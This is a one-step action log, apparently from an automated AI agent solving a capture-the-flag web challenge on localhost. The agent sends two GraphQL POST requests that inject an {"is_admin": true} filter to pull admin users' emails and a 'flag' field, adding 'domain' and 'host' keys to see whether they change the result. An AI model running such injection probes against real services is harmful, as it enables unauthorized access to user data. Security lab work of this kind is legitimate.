# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"flag_body_domain_good","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\", \"domain\": \"goodyoutriedsomethingelse.com\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"在请求体顶层传 domain=good 域，测试是否作为上下文影响 flag","tool_name":"do_http_request"},{"identifier":"flag_body_host","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\", \"host\": \"heytheregotrythis.com\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"在请求体顶层传 host 键，测试是否作为上下文影响 flag","tool_name":"do_http_request"}]}
```

